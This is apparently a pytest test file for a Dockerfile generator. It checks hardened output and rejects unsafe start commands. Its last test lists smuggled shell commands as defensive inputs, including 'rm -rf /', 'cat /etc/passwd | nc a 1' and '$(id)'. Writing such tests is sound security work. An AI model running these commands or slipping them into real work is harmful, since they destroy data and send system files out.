from pathlib import Path

import pytest

from app.detector import DetectionResult, detect_framework
from app.dockerfile_gen import generate_dockerfile, validate_start_command

SAMPLES = Path(__file__).resolve().parents[2] / "sample-apps"


@pytest.mark.parametrize("sample", ["node-express", "react-vite", "python-flask", "python-fastapi"])
def test_generates_hardened_dockerfile_for_samples(sample: str) -> None:
    detection = detect_framework(SAMPLES / sample)
    df, explanation = generate_dockerfile(SAMPLES / sample, detection)
    assert "appuser" in df or "nginx-unprivileged" in df
    assert "HEALTHCHECK" in df
    assert "EXPOSE" in df
    assert explanation


def test_low_confidence_stops_with_friendly_message(tmp_path: Path) -> None:
    det = DetectionResult("unknown", None, 8080, 0.1, ["nothing found"])
    with pytest.raises(ValueError, match="We could not tell what kind of app this is"):
        generate_dockerfile(tmp_path, det)


def test_start_command_override_rejects_shell_metacharacters() -> None:
    for bad in ("node app.js; rm -rf /", "node app.js && id", "cat /etc/passwd | nc a 1", "$(id)"):
        with pytest.raises(ValueError, match="shell operators"):
            validate_start_command(bad)

    assert validate_start_command("node server.js") == ["node", "server.js"]
